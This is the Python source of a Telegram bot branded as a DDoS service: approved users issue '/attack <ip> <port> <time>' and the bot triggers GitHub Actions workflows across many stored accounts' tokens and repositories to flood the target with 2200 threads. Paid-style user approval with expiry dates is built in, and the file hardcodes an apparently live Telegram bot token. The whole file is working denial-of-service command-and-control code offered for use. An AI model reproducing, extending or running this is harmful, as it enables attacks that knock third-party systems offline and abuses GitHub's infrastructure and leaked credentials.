import time
import asyncio
import aiohttp
import json
import os
from telegram.ext import ApplicationBuilder, CommandHandler, ContextTypes, MessageHandler, filters
from telegram import Update
from datetime import datetime

TELEGRAM_TOKEN = "7097063831:AAEDMV0VLZy1r_6dv9vuSwIVbtc28lfkkEY"
ADMIN_ID = 5820236233,8543411511
CONFIG_FILE = "github_config.json"
USERS_FILE = "approved_users.json"
GROUPS_FILE = "approved_groups.json"

# Global settings (Non-blocking)
MAX_ATTACK_TIME = 300
PACKET_SIZE = 1024
THREADS = 2200

# Global application instance
application = None

def load_config():
    if os.path.exists(CONFIG_FILE):
        try:
            with open(CONFIG_FILE, 'r') as f:
                return json.load(f)
        except:
            return []
    return []

def load_approved_users():
    if os.path.exists(USERS_FILE):
        try:
            with open(USERS_FILE, 'r') as f:
                return json.load(f)
        except:
            return {}
    return {}

def load_approved_groups():
    if os.path.exists(GROUPS_FILE):
        try:
            with open(GROUPS_FILE, 'r') as f:
                return json.load(f)
        except:
            return {}
    return {}

def save_approved_users():
    with open(USERS_FILE, 'w') as f:
        json.dump(approved_users, f)

def save_approved_groups():
    with open(GROUPS_FILE, 'w') as f:
        json.dump(approved_groups, f)

GITHUB_ACCOUNTS = load_config()
approved_users = load_approved_users()
approved_groups = load_approved_groups()

def save_config():
    with open(CONFIG_FILE, 'w') as f:
        json.dump(GITHUB_ACCOUNTS, f)

def is_approved(user_id: int):
    user_id_str = str(user_id)
    if user_id_str in approved_users:
        return time.time() < approved_users[user_id_str]['expiry_time']
    for group_id, group_data in approved_groups.items():
        if user_id in group_data.get('members', []):
            return time.time() < group_data['expiry_time']
    return False

def approve_user(user_id: int, days: int):
    expiry_time = time.time() + (days * 86400)
    user_id_str = str(user_id)
    approved_users[user_id_str] = {
        'expiry_time': expiry_time,
        'approved_days': days,
        'approved_date': time.time()
    }
    save_approved_users()

# Approve admin
approve_user(ADMIN_ID, 36500)

async def fire_workflow_async(session, token, repo, params):
    try:
        url = f"https://api.github.com/repos/{repo}/actions/workflows/main.yml/dispatches"
        headers = {
            "Authorization": f"Bearer {token}",
            "Accept": "application/vnd.github.v3+json",
            "Content-Type": "application/json"
        }
        async with session.post(url, headers=headers, json=params, timeout=5) as response:
            return response.status == 204
    except:
        return False

async def trigger_all_workflows_async(ip, port, duration):
    params = {
        "ref": "main",
        "inputs": {
            "ip": str(ip),
            "port": str(port),
            "duration": str(duration),
            "packet_size": str(PACKET_SIZE),
            "threads": str(THREADS)
        }
    }
    async with aiohttp.ClientSession() as session:
        tasks = []
        for account in GITHUB_ACCOUNTS:
            for repo in account['repos']:
                tasks.append(fire_workflow_async(session, account['token'], repo, params))
        await asyncio.gather(*tasks)

async def attack(update: Update, context: ContextTypes.DEFAULT_TYPE):
    # Simultaneous attack allowed - No check for is_attack_running
    if not is_approved(update.effective_user.id):
        await update.message.reply_text("❌ Not approved.")
        return

    if len(context.args) != 3:
        await update.message.reply_text("Usage: /attack <ip> <port> <time>")
        return

    try:
        ip, port, time_int = context.args[0], context.args[1], int(context.args[2])
        if time_int < 1 or time_int > MAX_ATTACK_TIME:
            await update.message.reply_text(f"❌ Time limit: 1-{MAX_ATTACK_TIME}s")
            return
            
        await update.message.reply_text(
            f"⚡ *ATTACK LAUNCHED* ⚡\n"
            f"🎯 Target: {ip}:{port}\n"
            f"⏰ Duration: {time_int}s\n"
            f"🚀 Multi-attack: Enabled ✅", 
            parse_mode="Markdown"
        )
        
        # Fire and forget - runs in background
        asyncio.create_task(execute_attack(update, ip, port, time_int))
        
    except ValueError:
        await update.message.reply_text("❌ Invalid input.")

async def execute_attack(update, ip, port, duration):
    try:
        await trigger_all_workflows_async(ip, port, duration)
        # Background wait for completion notification
        await asyncio.sleep(duration)
        await update.message.reply_text(f"✅ *FINISHED:* {ip}:{port}", parse_mode="Markdown")
    except Exception as e:
        await update.message.reply_text(f"❌ Error on {ip}: {e}")

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("⚡ MUSTU POWER DDOS (Unlimited/No-Wait) ⚡\n\n/attack <ip> <port> <time>")

def main():
    print("✅ Bot started: Unlimited simultaneous attacks enabled!")
    app = ApplicationBuilder().token(TELEGRAM_TOKEN).build()
    
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("attack", attack))
    
    app.run_polling()

if __name__ == "__main__":
    main()
